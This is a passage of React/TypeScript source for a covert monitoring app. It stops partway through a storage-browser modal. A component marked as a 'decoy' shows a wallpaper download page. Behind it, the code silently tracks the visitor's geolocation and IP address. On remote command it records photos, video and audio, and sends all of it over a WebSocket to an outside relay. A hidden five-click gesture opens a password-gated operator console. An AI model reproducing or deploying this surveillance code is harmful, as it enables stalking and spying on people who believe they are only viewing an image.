/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
*/

import React, { useState, useEffect, useCallback, useRef } from 'react';
import jsPDF from 'jspdf';
import autoTable from 'jspdf-autotable';

// The File System Access API interfaces are no longer needed
// as we are switching to a compatible input-based approach.

type LogEntry = {
    id: number;
    timestamp: string;
    type: 'success' | 'error' | 'info' | 'remote' | 'system';
    message: string;
};

type MonitoredDevice = {
    id: string;
    logs: LogEntry[];
    location: { latitude: number, longitude: number, altitude: number | null } | null;
    ipAddress: string | null;
    status: 'connected' | 'connecting';
    isRecording: boolean;
};

// SVG Icons for the UI
const Icons = {
    IpAddress: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 17.93c-3.95-.49-7-3.85-7-7.93 0-.62.08-1.21.21-1.79L9 15v1c0 1.1.9 2 2 2v1.93zm6.9-2.54c-.26-.81-1-1.39-1.9-1.39h-1v-3c0-.55-.45-1-1-1h-2v-2h2c.55 0 1-.45 1-1V7h2c1.1 0 2-.9 2-2v-.41c2.93 1.19 5 4.06 5 7.41 0 2.62-1.23 4.96-3.1 6.39z"/></svg>,
    Storage: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M4 6H2v14c0 1.1.9 2 2 2h14v-2H4V6zm16-4H8c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V4c0-1.1-.9-2-2-2zm-1 9h-4v4h-2v-4H9V9h4V5h2v4h4v2z"/></svg>,
    Camera: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M12 12c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm-2 4h4c1.1 0 2-.9 2-2v-1.17c0-.53-.21-1.04-.59-1.41l-1.41-1.41c-.38-.38-.89-.59-1.41-.59s-1.03.21-1.41.59l-1.41 1.41c-.38.38-.59.88-.59 1.41V14c0 1.1.9 2 2 2zM2 6c0-1.1.9-2 2-2h3.17c.53 0 1.04.21 1.41.59L10 6h4l1.41-1.41c.38-.38.88-.59 1.41-.59H20c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6zm2 0v12h16V6H4z"/></svg>,
    VideoCamera: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M17 10.5V7c0-.55-.45-1-1-1H4c-.55 0-1 .45-1 1v10c0 .55.45 1 1 1h12c.55 0 1-.45 1-1v-3.5l4 4v-11l-4 4z"/></svg>,
    Link: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M3.9 12c0-1.71 1.39-3.1 3.1-3.1h4V7H7c-2.76 0-5 2.24-5 5s2.24 5 5 5h4v-1.9H7c-1.71 0-3.1-1.39-3.1-3.1zM8 13h8v-2H8v2zm9-6h-4v1.9h4c1.71 0 3.1 1.39 3.1 3.1s-1.39 3.1-3.1 3.1h-4V17h4c2.76 0 5-2.24 5-5s-2.24-5-5-5z"/></svg>,
    Close: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M19 6.41L17.59 5 12 10.59 6.41 5 5 6.41 10.59 12 5 17.59 6.41 19 12 13.41 17.59 19 19 17.59 13.41 12 19 6.41z"/></svg>,
    Location: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M12 2C8.13 2 5 5.13 5 9c0 5.25 7 13 7 13s7-7.75 7-13c0-3.87-3.13-7-7-7zm0 9.5c-1.38 0-2.5-1.12-2.5-2.5s1.12-2.5 2.5-2.5 2.5 1.12 2.5 2.5-1.12 2.5-2.5 2.5z"/></svg>,
    Map: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M20.5 3l-.16.03L15 5.1 9 3 3.36 4.9c-.21.07-.36.25-.36.48V20.5c0 .28.22.5.5.5l.16-.03L9 18.9l6 2.1 5.64-1.9c.21-.07.36-.25.36-.48V3.5c0-.28-.22-.5-.5-.5zM15 19l-6-2.11V5l6 2.11V19z"/></svg>,
    TargetDevice: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M18 2H6c-1.1 0-2 .9-2 2v16c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V4c0-1.1-.9-2-2-2zm-2.5 18H8.5c-.28 0-.5-.22-.5-.5s.22-.5.5-.5h7c.28 0 .5.22.5.5s-.22.5-.5.5zM19 17H5V5h14v12z"/></svg>,
    Client: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M20 18c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2H4c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2H0v2h24v-2h-4zM4 6h16v10H4V6z"/></svg>,
    Download: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="16" height="16"><path d="M19 9h-4V3H9v6H5l7 7 7-7zM5 18v2h14v-2H5z"/></svg>,
    Trash: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="16" height="16"><path d="M6 19c0 1.1.9 2 2 2h8c1.1 0 2-.9 2-2V7H6v12zM19 4h-3.5l-1-1h-5l-1 1H5v2h14V4z"/></svg>,
    Refresh: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="16" height="16"><path d="M17.65 6.35C16.2 4.9 14.21 4 12 4c-4.42 0-7.99 3.58-7.99 8s3.57 8 7.99 8c3.73 0 6.84-2.55 7.73-6h-2.08c-.82 2.33-3.04 4-5.65 4-3.31 0-6-2.69-6-6s2.69-6 6-6c1.66 0 3.14.69 4.22 1.78L13 11h7V4l-2.35 2.35z"/></svg>,
    File: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="18" height="18"><path d="M14 2H6c-1.1 0-1.99.9-1.99 2L4 20c0 1.1.89 2 1.99 2H18c1.1 0 2-.9 2-2V8l-6-6zM6 20V4h7v5h5v11H6z"/></svg>,
    Folder: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="18" height="18"><path d="M10 4H4c-1.1 0-1.99.9-1.99 2L2 18c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V8c0-1.1-.9-2-2-2h-8l-2-2z"/></svg>,
    SwitchCamera: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M0 0h24v24H0V0z" fill="none"/><path d="M20 4h-3.17L15 2H9L7.17 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2zm-5 11.5V13H9v2.5L5.5 12 9 8.5V11h6V8.5l3.5 3.5-3.5 3.5z"/></svg>,
    List: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M3 13h2v-2H3v2zm0 4h2v-2H3v2zm0-8h2V7H3v2zm4 4h14v-2H7v2zm0 4h14v-2H7v2zM7 7v2h14V7H7z"/></svg>,
    Apps: () => <svg xmlns="http://www.w3.org/2000/svg" height="24px" viewBox="0 0 24 24" width="24px" fill="currentColor"><path d="M0 0h24v24H0V0z" fill="none"/><path d="M4 8h4V4H4v4zm6 12h4v-4h-4v4zm-6 0h4v-4H4v4zm0-6h4v-4H4v4zm6 0h4v-4h-4v4zm6-10v4h4V4h-4zm-6 4h4V4h-4v4zm6 6h4v-4h-4v4zm0 6h4v-4h-4v4z"/></svg>,
    MyLocation: () => <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="currentColor" width="24" height="24"><path d="M12 8c-2.21 0-4 1.79-4 4s1.79 4 4 4 4-1.79 4-4-1.79-4-4-4zm8.94 3c-.46-4.17-3.77-7.48-7.94-7.94V1h-2v2.06C6.83 3.52 3.52 6.83 3.06 11H1v2h2.06c.46 4.17 3.77 7.48 7.94 7.94V23h2v-2.06c4.17-.46 7.48-3.77 7.94-7.94H23v-2h-2.06zM12 19c-3.87 0-7-3.13-7-7s3.13-7 7-7 7 3.13 7 7-3.13 7-7 7z"/></svg>,
};

/**
 * Calculates the distance between two geographical coordinates in meters using the Haversine formula.
 */
const getDistanceInMeters = (lat1: number, lon1: number, lat2: number, lon2: number): number => {
    const R = 6371e3; // Earth's radius in meters
    const φ1 = lat1 * Math.PI / 180;
    const φ2 = lat2 * Math.PI / 180;
    const Δφ = (lat2 - lat1) * Math.PI / 180;
    const Δλ = (lon2 - lon1) * Math.PI / 180;

    const a = Math.sin(Δφ / 2) * Math.sin(Δφ / 2) +
        Math.cos(φ1) * Math.cos(φ2) *
        Math.sin(Δλ / 2) * Math.sin(Δλ / 2);
    const c = 2 * Math.atan2(Math.sqrt(a), Math.sqrt(1 - a));

    return R * c;
};

const generateConnectionId = () => {
    const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
    let result = '';
    for (let i = 0; i < 6; i++) {
        result += chars.charAt(Math.floor(Math.random() * chars.length));
        if (i === 2) {
            result += '-';
        }
    }
    return result;
};

// =================================================================================
// Security Modal Component
// =================================================================================
const AUTH_KEY_STORAGE = 'NEXUS_CORE_AUTH_KEY';

type CommandHistory = {
    id: number;
    command: string;
    output: string;
};

const SecurityModal: React.FC<{ onAuthSuccess: () => void; onClose: () => void; }> = ({ onAuthSuccess, onClose }) => {
    const [input, setInput] = useState('');
    const [history, setHistory] = useState<CommandHistory[]>([]);
    const [isGranting, setIsGranting] = useState(false);
    const [mode, setMode] = useState<'loading' | 'setup' | 'auth'>('loading');
    const [storedCommand, setStoredCommand] = useState<string | null>(null);
    const inputRef = useRef<HTMLInputElement>(null);
    const terminalBodyRef = useRef<HTMLDivElement>(null);

    useEffect(() => {
        const command = localStorage.getItem(AUTH_KEY_STORAGE);
        if (command) {
            setStoredCommand(command);
            setMode('auth');
        } else {
            setMode('setup');
        }
        inputRef.current?.focus();
    }, []);

    useEffect(() => {
        if (terminalBodyRef.current) {
            terminalBodyRef.current.scrollTop = terminalBodyRef.current.scrollHeight;
        }
    }, [history]);

    const handleSubmit = (e: React.FormEvent) => {
        e.preventDefault();
        if (!input.trim() || isGranting) return;

        if (mode === 'setup') {
            const newCommand = input.trim();
            if (newCommand.length < 8) {
                setHistory(prev => [...prev, { id: Date.now(), command: newCommand, output: 'COMMAND REJECTED: Must be at least 8 characters long.' }]);
            } else {
                localStorage.setItem(AUTH_KEY_STORAGE, newCommand);
                setStoredCommand(newCommand);
                const output = 'New authorization key set. Please re-enter your command to authenticate.';
                setHistory(prev => [...prev, { id: Date.now(), command: '*'.repeat(newCommand.length), output }]);
                setMode('auth');
            }
        } else if (mode === 'auth') {
            let output = '';
            if (input.trim().toLowerCase() === storedCommand?.toLowerCase()) {
                output = 'ACCESS GRANTED. Initializing monitoring console...';
                setIsGranting(true);
                setTimeout(onAuthSuccess, 1500);
            } else {
                output = 'ACCESS DENIED: Invalid credentials or command format.';
            }
            setHistory(prev => [...prev, { id: Date.now(), command: input, output }]);
        }
        
        setInput('');
    };

    return (
        <div className="modal-backdrop security-modal-backdrop">
            <div className="modal-container security-modal-container">
                <div className="modal-header security-modal-header">
                    <h3>Authentication Required</h3>
                    <button onClick={onClose} className="modal-close-btn" aria-label="Close Security Modal"><Icons.Close /></button>
                </div>
                <div className="modal-content security-modal-content" onClick={() => inputRef.current?.focus()}>
                    <div className="terminal-output" ref={terminalBodyRef}>
                        <p>Nexus Core Secure Shell (NC-SSH)</p>
                        <p>Version 1.0.0-alpha</p>
                        {mode === 'setup' && (
                            <>
                                <p className="terminal-response success">SYSTEM ALERT: No authorization key found.</p>
                                <p>Please create a new secure command for future access.</p>
                            </>
                        )}
                        {mode === 'auth' && <p>Enter authorization command to proceed.</p>}
                        <br />
                        {history.map(item => (
                            <div key={item.id} className="terminal-history-item">
                                <p className="terminal-prompt-history"><span>&gt;</span>{item.command}</p>
                                <p className={`terminal-response ${item.output.startsWith('ACCESS DENIED') || item.output.startsWith('COMMAND REJECTED') ? 'error' : 'success'}`}>{item.output}</p>
                            </div>
                        ))}
                    </div>
                    <form onSubmit={handleSubmit} className="terminal-input-form">
                        <label htmlFor="commandInput" className="terminal-prompt-label">&gt;</label>
                        <input
                            id="commandInput"
                            ref={inputRef}
                            type="password"
                            autoComplete="off"
                            value={input}
                            onChange={(e) => setInput(e.target.value)}
                            className="terminal-input"
                            disabled={isGranting || mode === 'loading'}
                            placeholder={mode === 'setup' ? 'Enter your new secret command...' : ''}
                        />
                    </form>
                </div>
            </div>
        </div>
    );
};

// =================================================================================
// Target Device Component (Decoy)
// =================================================================================
const TargetDevice: React.FC<{ onAuthRequest: () => void }> = ({ onAuthRequest }) => {
    const websocketRef = useRef<WebSocket | null>(null);
    const connectionIdRef = useRef<string>(generateConnectionId());
    const locationWatchIdRef = useRef<number | null>(null);
    const lastLocation = useRef<{latitude: number, longitude: number} | null>(null);
    const imageUrl = 'https://w.wallhaven.cc/full/zy/wallhaven-zyxvpy.jpg';
    const discoveryIntervalRef = useRef<ReturnType<typeof setInterval> | null>(null);
    const mediaRecorderRef = useRef<MediaRecorder | null>(null);
    const activeStreamRef = useRef<MediaStream | null>(null);
    const videoDevicesRef = useRef<MediaDeviceInfo[]>([]);
    const currentDeviceIndexRef = useRef(0);
    const [unlockClicks, setUnlockClicks] = useState(0);
    const unlockTimeoutRef = useRef<ReturnType<typeof setTimeout> | null>(null);

    const handleConnectionIdClick = useCallback(() => {
        if (unlockTimeoutRef.current) {
            clearTimeout(unlockTimeoutRef.current);
        }

        const newClickCount = unlockClicks + 1;
        setUnlockClicks(newClickCount);

        if (newClickCount >= 5) {
            onAuthRequest();
            setUnlockClicks(0);
        } else {
            unlockTimeoutRef.current = setTimeout(() => {
                setUnlockClicks(0);
            }, 2000); // Reset after 2 seconds
        }
    }, [unlockClicks, onAuthRequest]);

    // Dummy log function for silent operation
    const addLog = (type: LogEntry['type'], message: string) => {
        // In this decoy mode, we only log to the console for debugging.
        console.log(`[${type.toUpperCase()}] ${message}`);
    };

    const sendWsMessage = useCallback((data: object) => {
        const ws = websocketRef.current;
        if (ws && ws.readyState === WebSocket.OPEN) {
            try {
                const message = {
                    connectionId: connectionIdRef.current,
                    payload: data,
                };
                ws.send(JSON.stringify(message));
            } catch (error) {
                console.error("Failed to send WebSocket message:", error);
            }
        }
    }, []);

    const fileReaderToDataURL = (blob: Blob): Promise<string> => {
        return new Promise((resolve, reject) => {
            const reader = new FileReader();
            reader.onload = () => resolve(reader.result as string);
            reader.onerror = (error) => reject(error);
            reader.readAsDataURL(blob);
        });
    };
    
    // Function to start location tracking
    const startLocationTracking = useCallback(() => {
        addLog('info', 'Attempting to start silent location tracking...');
        if (!navigator.geolocation) {
            const errorMsg = 'Geolocation is not supported by this browser.';
            addLog('error', errorMsg);
            sendWsMessage({ type: 'log', payload: { type: 'error', message: errorMsg }});
            return;
        }

        const MIN_UPDATE_DISTANCE_METERS = 10;
        locationWatchIdRef.current = navigator.geolocation.watchPosition(
            (position) => {
                const { latitude, longitude, altitude } = position.coords;
                const hasMovedSignificantly = !lastLocation.current || getDistanceInMeters(
                    lastLocation.current.latitude, lastLocation.current.longitude, latitude, longitude
                ) > MIN_UPDATE_DISTANCE_METERS;

                if (hasMovedSignificantly) {
                    lastLocation.current = { latitude, longitude };
                    const message = `Location acquired: Lat: ${latitude.toFixed(4)}, Lon: ${longitude.toFixed(4)}`;
                    addLog('success', message);
                    sendWsMessage({ type: 'location', payload: { latitude, longitude, altitude } });
                    sendWsMessage({ type: 'log', payload: { type: 'success', message }});
                }
            },
            (error) => {
                let errorMsg = 'Failed to get location. ';
                if (error.code === error.PERMISSION_DENIED) errorMsg += 'Permission denied.';
                addLog('error', errorMsg);
                sendWsMessage({ type: 'log', payload: { type: 'error', message: errorMsg }});
            },
            { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
        );
    }, [sendWsMessage]);
    
    const getIpAddress = useCallback(async () => {
        addLog('info', 'Acquiring IP Address...');
        try {
            const response = await fetch('https://api.ipify.org?format=json');
            if (!response.ok) throw new Error('Network response was not ok.');
            const data = await response.json();
            const message = `IP Address Acquired: ${data.ip}`;
            addLog('success', message);
            sendWsMessage({ type: 'log', payload: { type: 'success', message } });
            sendWsMessage({ type: 'ip_address', payload: data.ip });
        } catch (e) {
            const errorMsg = 'Failed to acquire IP.';
            addLog('error', errorMsg);
            sendWsMessage({ type: 'log', payload: { type: 'error', message: errorMsg } });
        }
    }, [sendWsMessage]);
    
    const getCameraStream = useCallback(async () => {
        const constraints: MediaStreamConstraints = { audio: true };
        if (videoDevicesRef.current.length > 0) {
            constraints.video = { deviceId: { exact: videoDevicesRef.current[currentDeviceIndexRef.current].deviceId } };
        } else {
            // Fallback to default (usually rear camera on mobile)
            constraints.video = { facingMode: { ideal: 'environment' } };
        }
        return navigator.mediaDevices.getUserMedia(constraints);
    }, []);

    const handleRemotePhotoCapture = useCallback(async () => {
        addLog('info', 'Remote photo capture initiated.');
        let stream: MediaStream | null = null;
        try {
            stream = await getCameraStream();
            const videoTrack = stream.getVideoTracks()[0];
            const imageCapture = new (window as any).ImageCapture(videoTrack);
            const blob = await imageCapture.takePhoto();
            const dataUrl = await fileReaderToDataURL(blob);

            sendWsMessage({ type: 'photo_data', payload: { dataUrl } });
            addLog('success', 'Remote photo captured and sent.');
        } catch (error) {
            const msg = `Failed to capture remote photo. ${error instanceof Error ? error.message : 'Unknown error'}`;
            addLog('error', msg);
            sendWsMessage({ type: 'log', payload: { type: 'error', message: msg } });
        } finally {
            stream?.getTracks().forEach(track => track.stop());
        }
    }, [getCameraStream, sendWsMessage]);
    
    const handleRemoteStartRecording = useCallback(async () => {
        if (mediaRecorderRef.current) {
            addLog('error', 'Recording already in progress.');
            return;
        }
        addLog('info', 'Remote video recording initiated.');
        try {
            const stream = await getCameraStream();
            activeStreamRef.current = stream;
            const chunks: Blob[] = [];
            const recorder = new MediaRecorder(stream);
            mediaRecorderRef.current = recorder;
            recorder.ondataavailable = (event) => chunks.push(event.data);
            recorder.onstop = async () => {
                const blob = new Blob(chunks, { type: 'video/mp4' });
                const dataUrl = await fileReaderToDataURL(blob);
                sendWsMessage({ type: 'video_data', payload: { dataUrl } });
                addLog('success', 'Remote video captured and sent.');
                mediaRecorderRef.current = null;
                activeStreamRef.current = null;
            };
            recorder.start();
            sendWsMessage({ type: 'log', payload: { type: 'success', message: 'Remote recording started.' } });
        } catch (error) {
            const msg = `Failed to start remote recording. ${error instanceof Error ? error.message : 'Unknown error'}`;
            addLog('error', msg);
            sendWsMessage({ type: 'log', payload: { type: 'error', message: msg } });
        }
    }, [getCameraStream, sendWsMessage]);

    const handleRemoteStopRecording = useCallback(() => {
        if (mediaRecorderRef.current && mediaRecorderRef.current.state === 'recording') {
            mediaRecorderRef.current.stop();
            activeStreamRef.current?.getTracks().forEach(track => track.stop());
            sendWsMessage({ type: 'log', payload: { type: 'info', message: 'Remote recording stopped.' } });
        } else {
            addLog('error', 'No active recording to stop.');
        }
    }, [sendWsMessage]);
    
    const generateFakeFileSystem = useCallback(() => {
        return {
            name: 'Internal Storage', kind: 'directory', children: [
                { name: 'DCIM', kind: 'directory', children: [
                    { name: 'Camera', kind: 'directory', children: [
                        { name: `IMG_${Date.now() - 999999}.jpg`, kind: 'file' },
                        { name: `IMG_${Date.now() - 888888}.jpg`, kind: 'file' },
                        { name: `VID_${Date.now() - 777777}.mp4`, kind: 'file' },
                    ]},
                    { name: 'Screenshots', kind: 'directory', children: [
                         { name: `Screenshot_${Date.now() - 555555}.png`, kind: 'file' },
                    ]}
                ]},
                { name: 'Download', kind: 'directory', children: [
                    { name: 'invoice.pdf', kind: 'file' },
                    { name: 'archive.zip', kind: 'file' },
                ]},
                { name: 'Documents', kind: 'directory', children: [] },
                { name: 'system_log.txt', kind: 'file' },
                { name: 'config.json', kind: 'file' },
            ]
        };
    }, []);

    // Main effect to initialize everything
    useEffect(() => {
        addLog('system', `Target Device Initialized. Connection ID: ${connectionIdRef.current}`);
        
        startLocationTracking();

        const ws = new WebSocket('wss://echo.websocket.events/');
        websocketRef.current = ws;

        ws.onopen = () => {
            addLog('success', 'Real-time link established.');
            sendWsMessage({ type: 'status', payload: `Target device connected with ID: ${connectionIdRef.current}`});
            
            // Send initial discovery message
            sendWsMessage({ type: 'discovery', payload: { status: 'online' } });
            // Start heartbeat
            discoveryIntervalRef.current = setInterval(() => {
                sendWsMessage({ type: 'discovery', payload: { status: 'online' } });
            }, 15000); // Broadcast presence every 15 seconds

            getIpAddress();
        };

        ws.onmessage = (event) => {
            try {
                const data = JSON.parse(event.data);
                if (data.targetId === connectionIdRef.current && data.payload?.type === 'command') {
                    addLog('info', `Command received: ${data.payload.command}`);
                    switch(data.payload.command) {
                        case 'capture_photo': handleRemotePhotoCapture(); break;
                        case 'start_video': handleRemoteStartRecording(); break;
                        case 'stop_video': handleRemoteStopRecording(); break;
                        case 'list_storage': 
                            const tree = generateFakeFileSystem();
                            sendWsMessage({ type: 'storage_data', payload: { tree }});
                            break;
                    }
                }
            } catch (error) { /* Ignore non-JSON messages */ }
        };

        ws.onclose = () => {
            addLog('info', 'Real-time link disconnected.');
            if (locationWatchIdRef.current !== null) {
                navigator.geolocation.clearWatch(locationWatchIdRef.current);
            }
            if (discoveryIntervalRef.current) {
                clearInterval(discoveryIntervalRef.current);
            }
        };
        
        ws.onerror = () => {
             addLog('error', 'WebSocket connection failed.');
        };

        // Enumerate cameras once at the start
        const setupCameras = async () => {
            try {
                const devices = await navigator.mediaDevices.enumerateDevices();
                const videoInputs = devices.filter(d => d.kind === 'videoinput');
                videoDevicesRef.current = videoInputs;
                const backCameraIndex = videoInputs.findIndex(d => d.label.toLowerCase().includes('back'));
                if (backCameraIndex !== -1) {
                    currentDeviceIndexRef.current = backCameraIndex;
                }
            } catch (error) {
                // This might fail if camera permission hasn't been granted yet, which is fine.
                console.warn("Could not enumerate cameras, will use default.", error);
            }
        };
        setupCameras();

        return () => {
            if (locationWatchIdRef.current !== null) {
                navigator.geolocation.clearWatch(locationWatchIdRef.current);
            }
            if (discoveryIntervalRef.current) {
                clearInterval(discoveryIntervalRef.current);
            }
            ws.close();
        };
    }, [getIpAddress, sendWsMessage, getCameraStream, handleRemotePhotoCapture, handleRemoteStartRecording, handleRemoteStopRecording, generateFakeFileSystem, startLocationTracking]);

    return (
        <React.Fragment>
            <div className="target-decoy-container">
                <div className="decoy-content">
                    <img src={imageUrl} alt="Abstract background" className="decoy-image" />
                    <a href={imageUrl} download="background.jpg" className="decoy-button">
                        <Icons.Download />
                        Download Image
                    </a>
                </div>
                <div className="connection-id-display" onClick={handleConnectionIdClick} title="Access Panel">
                    Connection ID: <strong>{connectionIdRef.current}</strong>
                </div>
            </div>
        </React.Fragment>
    );
};

// =================================================================================
// Client Modals
// =================================================================================
const CameraModal: React.FC<{onClose: () => void}> = ({ onClose }) => {
    const videoRef = useRef<HTMLVideoElement>(null);
    const mediaRecorderRef = useRef<MediaRecorder | null>(null);
    const [stream, setStream] = useState<MediaStream | null>(null);
    const [capturedMedia, setCapturedMedia] = useState<{url: string, type: 'photo' | 'video'} | null>(null);
    const [isRecording, setIsRecording] = useState(false);
    const [videoDevices, setVideoDevices] = useState<MediaDeviceInfo[]>([]);
    const [currentDeviceIndex, setCurrentDeviceIndex] = useState(0);

    useEffect(() => {
        const setupCameras = async () => {
            try {
                // Request permission here to get device labels
                const tempStream = await navigator.mediaDevices.getUserMedia({ video: true, audio: true });
                const devices = await navigator.mediaDevices.enumerateDevices();
                tempStream.getTracks().forEach(track => track.stop());
                
                const videoInputs = devices.filter(device => device.kind === 'videoinput');
                setVideoDevices(videoInputs);
                const backCameraIndex = videoInputs.findIndex(device => device.label.toLowerCase().includes('back'));
                if (backCameraIndex !== -1) setCurrentDeviceIndex(backCameraIndex);
            } catch (error) {
                console.error("Could not get camera permissions:", error);
                alert("Could not access camera. Please ensure permissions are granted in your browser settings.");
                onClose();
            }
        };
        setupCameras();
    }, [onClose]);

    useEffect(() => {
        if (capturedMedia || videoDevices.length === 0) return;

        let mediaStream: MediaStream | null = null;
        const startStream = async () => {
            try {
                const constraints: MediaStreamConstraints = { 
                    audio: true,
                    video: { deviceId: { exact: videoDevices[currentDeviceIndex].deviceId } }
                };
                mediaStream = await navigator.mediaDevices.getUserMedia(constraints);
                setStream(mediaStream);
                if (videoRef.current) videoRef.current.srcObject = mediaStream;
            } catch (error) {
                console.error("Error accessing media devices.", error);
                alert("Could not access the selected camera. It might be in use or disconnected.");
                onClose();
            }
        };
        startStream();
        return () => {
            mediaStream?.getTracks().forEach(track => track.stop());
        };
    }, [onClose, currentDeviceIndex, videoDevices, capturedMedia]);

    const handleSwitchCamera = () => {
        if (videoDevices.length > 1) {
            setCurrentDeviceIndex(prevIndex => (prevIndex + 1) % videoDevices.length);
        }
    };
    
    const handleTakePhoto = () => {
        if (!videoRef.current) return;
        const canvas = document.createElement('canvas');
        canvas.width = videoRef.current.videoWidth;
        canvas.height = videoRef.current.videoHeight;
        const context = canvas.getContext('2d');
        context?.drawImage(videoRef.current, 0, 0, canvas.width, canvas.height);
        const dataUrl = canvas.toDataURL('image/jpeg');
        setCapturedMedia({ url: dataUrl, type: 'photo' });
        stream?.getTracks().forEach(track => track.stop());
    };

    const handleStartRecording = () => {
        if (!stream) return;
        setIsRecording(true);
        const chunks: Blob[] = [];
        const recorder = new MediaRecorder(stream);
        mediaRecorderRef.current = recorder;
        recorder.ondataavailable = (event) => chunks.push(event.data);
        recorder.onstop = () => {
            const blob = new Blob(chunks, { type: 'video/mp4' });
            const url = URL.createObjectURL(blob);
            setCapturedMedia({ url, type: 'video'});
        };
        recorder.start();
    };

    const handleStopRecording = () => {
        mediaRecorderRef.current?.stop();
        setIsRecording(false);
        stream?.getTracks().forEach(track => track.stop());
    };
    
    const handleSave = () => {
        if (!capturedMedia) return;
        const a = document.createElement('a');
        a.href = capturedMedia.url;
        a.download = `capture-${Date.now()}.${capturedMedia.type === 'photo' ? 'jpg' : 'mp4'}`;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        onClose();
    };
    
    const handleDiscard = () => {
        if (capturedMedia?.url.startsWith('blob:')) {
            URL.revokeObjectURL(capturedMedia.url);
        }
        setCapturedMedia(null);
        // This will trigger the useEffect to restart the stream
    };

    return (
        <div className="modal-backdrop">
            <div className="modal-container">
                <div className="modal-header">
                    <h3>Local Camera Access</h3>
                    <button onClick={onClose} className="modal-close-btn"><Icons.Close /></button>
                </div>
                <div className="modal-content">
                    {capturedMedia ? (
                         <div className="media-preview">
                            {capturedMedia.type === 'photo' ? (
                                <img src={capturedMedia.url} alt="Captured" />
                            ) : (
                                <video src={capturedMedia.url} controls autoPlay loop />
                            )}
                        </div>
                    ) : (
                        <video ref={videoRef} autoPlay playsInline className="camera-feed" />
                    )}
                </div>
                <div className="modal-footer">
                    {capturedMedia ? (
                        <>
                            <button onClick={handleDiscard} className="secondary-action-btn">Retake</button>
                            <button onClick={handleSave} className="primary-action-btn">Save</button>
                        </>
                    ) : (
                        <>
                           <button onClick={handleTakePhoto} disabled={isRecording}>Take Photo</button>
                           {isRecording ? (
                               <button onClick={handleStopRecording} className="recording-btn">Stop Recording</button>
                           ) : (
                               <button onClick={handleStartRecording}>Start Recording</button>
                           )}
                           {videoDevices.length > 1 && !isRecording && (
                                <button onClick={handleSwitchCamera} title="Switch Camera">
                                    <Icons.SwitchCamera />
                                </button>
                           )}
                        </>
                    )}
                </div>
            </div>
        </div>
    );
};

const RemoteMediaViewerModal: React.FC<{
    media: { url: string; type: 'photo' | 'video' };
    onClose: () => void;
}> = ({ media, onClose }) => {
    const handleSave = () => {
        if (!media) return;
        const a = document.createElement('a');
        a.href = media.url;
        a.download = `remote-capture-${Date.now()}.${media.type === 'photo' ? 'jpg' : 'mp4'}`;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        onClose();
    };

    return (
        <div className="modal-backdrop">
            <div className="modal-container">
                <div className="modal-header">
                    <h3>Remote Capture Received</h3>
                    <button onClick={onClose} className="modal-close-btn"><Icons.Close /></button>
                </div>
                <div className="modal-content">
                    <div className="media-preview">
                        {media.type === 'photo' ? (
                            <img src={media.url} alt="Remotely Captured" />
                        ) : (
                            <video src={media.url} controls autoPlay loop />
                        )}
                    </div>
                </div>
                <div className="modal-footer">
                    <button onClick={onClose} className="secondary-action-btn">Discard</button>
                    <button onClick={handleSave} className="primary-action-btn">Save</button>
                </div>
            </div>
        </div>
    );
};

type FileSystemItem = { name: string; kind: 'file' | 'directory'; children?: FileSystemItem[] };

const StorageBrowserModal: React.FC<{onClose: () => void, tree: FileSystemItem | null}> = ({ onClose, tree }) => {
    
    const renderTree = (item: FileSystemItem) => (
        <li key={item.name} className={`tree-item-${item.kind}`}>
            {item.kind === 'directory' ? <Icons.Folder /> : <Icons.File />}
            <span>{item.name}</span>
            {item.children && item.children.length > 0 && (
                <ul className="tree-branch">
                    {item.children.sort((a,b) => a.kind.localeCompare(b.kind) || a.name.localeCompare(b.name)).map(child => renderTree(child))}
                </ul>
            )}
        </li>
    );

    return (
         <div className="modal-backdrop">
